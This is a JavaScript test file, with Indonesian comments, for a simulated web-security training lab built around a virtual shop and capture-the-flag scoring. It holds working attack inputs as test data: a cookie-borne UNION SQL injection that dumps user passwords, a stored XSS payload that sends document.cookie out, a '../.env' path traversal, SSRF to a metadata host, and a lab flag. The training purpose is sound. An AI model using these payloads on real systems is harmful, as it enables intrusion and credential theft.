// LAB-0 spike: tes mesin dunia virtual + kasus bercabang mini ujung-ke-ujung
// dengan SQLite resmi (@sqlite.org/sqlite-wasm) sebagai adapter — SQLi dieksekusi engine
// sungguhan. Jalankan: node --test tests/lab0-spike.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import sqlite3InitModule from '@sqlite.org/sqlite-wasm';
import { officialAdapter } from '../src/lib/lab/sqlite-adapter.ts';
import { VirtualWorld, SEED_SQL, verifyFlag } from '../src/lib/lab-spike/engine.ts';
import { runCommand, complete } from '../src/lib/lab-spike/terminal.ts';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const sqlite3 = await sqlite3InitModule();

function newWorld() {
  const db = officialAdapter(sqlite3);
  db.exec(SEED_SQL);
  return new VirtualWorld(db);
}
const get = (w, url, cookies) => w.handle({ method: 'GET', url, cookies });

test('router virtual: beranda katalog, host internal tidak terjangkau langsung', () => {
  const w = newWorld();
  const home = get(w, 'http://toko.local/');
  assert.equal(home.status, 200);
  assert.match(home.body, /Kopi Robusta/);
  assert.equal(get(w, 'http://metadata.local/').status, 403);
  assert.equal(get(w, 'http://toko.local/tidak-ada').status, 404);
});

test('kasus bercabang: WAF memblokir UNION di q, vektor cookie alternatif sah', () => {
  const w = newWorld();
  // Recon: quote tunggal -> error SQL asli terlihat
  const err = get(w, "http://toko.local/cari?q='");
  assert.equal(err.status, 500);
  assert.match(err.body, /Galat database/);
  // Vektor A ditutup WAF
  const blocked = get(w, 'http://toko.local/cari?q=' + encodeURIComponent("' UNION SELECT email,sandi,catatan FROM pengguna--"));
  assert.equal(blocked.status, 403);
  assert.match(blocked.body, /WAF/);
  assert.equal(w.assessment().dumpPengguna, false);
  // Vektor B: cookie preferensi masuk ORDER BY tanpa saringan -> UNION dump
  const payload = "x' UNION SELECT email,sandi,catatan FROM pengguna--";
  const dump = get(w, 'http://toko.local/cari?q=zzz', { kategori: payload });
  assert.equal(dump.status, 200);
  assert.match(dump.body, /admin@toko\.local/);
  assert.match(dump.body, /FTK\{lab0_/);
  const a = w.assessment();
  assert.equal(a.dumpPengguna, true);
  assert.equal(a.selesai, true);
  assert.ok(a.jalur.some((e) => e.aksi === 'waf-blokir'));
  assert.ok(a.jalur.some((e) => e.aksi === 'dump-pengguna'));
});

test('kebisingan menaikkan kewaspadaan dan membatalkan sesi', () => {
  const w = newWorld();
  const login = w.handle({ method: 'POST', url: 'http://toko.local/login', body: 'email=sari%40mail.local&sandi=kopi123' });
  assert.equal(login.status, 200);
  const token = login.setCookies.sesi;
  assert.equal(get(w, 'http://toko.local/profil', { sesi: token }).status, 200);
  // 6 probe bising -> kewaspadaan 2 -> sesi dibatalkan admin virtual
  for (let i = 0; i < 6; i++) get(w, 'http://toko.local/cari?q=' + encodeURIComponent("' UNION SELECT 1--"));
  const a = w.assessment();
  assert.equal(a.kewaspadaan, 2);
  assert.equal(a.sesiDibatalkan, true);
  assert.equal(get(w, 'http://toko.local/profil', { sesi: token }).status, 401);
});

test('lockout login sesudah 5 gagal, pulih sesudah waktu virtual', () => {
  const w = newWorld();
  for (let i = 0; i < 5; i++) {
    w.handle({ method: 'POST', url: 'http://toko.local/login', body: 'email=sari%40mail.local&sandi=salah' });
  }
  assert.equal(w.assessment().lockoutTerjadi, true);
  const locked = w.handle({ method: 'POST', url: 'http://toko.local/login', body: 'email=sari%40mail.local&sandi=kopi123' });
  assert.equal(locked.status, 429);
  for (let i = 0; i < 61; i++) get(w, 'http://toko.local/');
  const ok = w.handle({ method: 'POST', url: 'http://toko.local/login', body: 'email=sari%40mail.local&sandi=kopi123' });
  assert.equal(ok.status, 200);
});

test('stored XSS: publik ter-escape, moderasi mentah (sink), callback tercatat', () => {
  const w = newWorld();
  const payload = `<script>parent.postMessage({lab:'xss',cookie:document.cookie},'*')<\/script>`;
  w.handle({ method: 'POST', url: 'http://toko.local/ulasan', body: 'penulis=Eve&isi=' + encodeURIComponent(payload) });
  assert.doesNotMatch(get(w, 'http://toko.local/ulasan').body, /<script>parent/);
  assert.match(get(w, 'http://toko.local/admin/ulasan').body, /<script>parent\.postMessage/);
  w.recordXssCallback('cookie admin virtual tiba di callback');
  assert.equal(w.assessment().xssTersimpanMenyala, true);
});

test('VFS traversal dan SSRF internal', () => {
  const w = newWorld();
  assert.equal(get(w, 'http://toko.local/berkas?nama=robots.txt').status, 200);
  const trav = get(w, 'http://toko.local/berkas?nama=' + encodeURIComponent('../.env'));
  assert.match(trav.body, /DB_HOST/);
  assert.equal(w.assessment().traversalTerbaca, true);
  const ssrf = get(w, 'http://toko.local/ambil?url=' + encodeURIComponent('http://metadata.local/token'));
  assert.match(ssrf.body, /token-metadata-virtual/);
  assert.equal(w.assessment().ssrfInternal, true);
});

test('reset persis: dunia baru identik sidiknya, penilaian jalur membedakan kebisingan', () => {
  const a = newWorld();
  const b = newWorld();
  assert.equal(a.fingerprint(), b.fingerprint());
  // Jalur senyap langsung vektor B vs jalur bising: skor berbeda
  get(a, 'http://toko.local/cari?q=zzz', { kategori: "x' UNION SELECT email,sandi,catatan FROM pengguna--" });
  for (let i = 0; i < 4; i++) get(b, 'http://toko.local/cari?q=' + encodeURIComponent("' UNION SELECT 1--"));
  get(b, 'http://toko.local/cari?q=zzz', { kategori: "x' UNION SELECT email,sandi,catatan FROM pengguna--" });
  assert.ok(a.assessment().skorJalur > b.assessment().skorJalur);
});

test('flag terverifikasi dari hash', async () => {
  assert.equal(await verifyFlag('FTK{lab0_kasus_bercabang_terbukti}'), true);
  assert.equal(await verifyFlag('FTK{salah}'), false);
});

test('terminal: curl cookie, ffuf-lite, base64, jwt, completion', () => {
  const w = newWorld();
  const r = runCommand(w, `curl -H "Cookie: kategori=x' UNION SELECT email,sandi,catatan FROM pengguna--" "http://toko.local/cari?q=zzz"`, []);
  assert.match(r.lines.join('\n'), /admin@toko\.local/);
  assert.ok(r.request);
  const f = runCommand(newWorld(), 'ffuf-lite http://toko.local/FUZZ', []);
  assert.match(f.lines.join('\n'), /admin/);
  assert.deepEqual(runCommand(w, 'base64 halo', []).lines, ['aGFsbw==']);
  assert.deepEqual(runCommand(w, 'base64 -d aGFsbw==', []).lines, ['halo']);
  assert.deepEqual(complete('cu'), ['curl']);
  assert.match(runCommand(w, 'dig metadata.local', []).lines[0], /169\.254/);
});
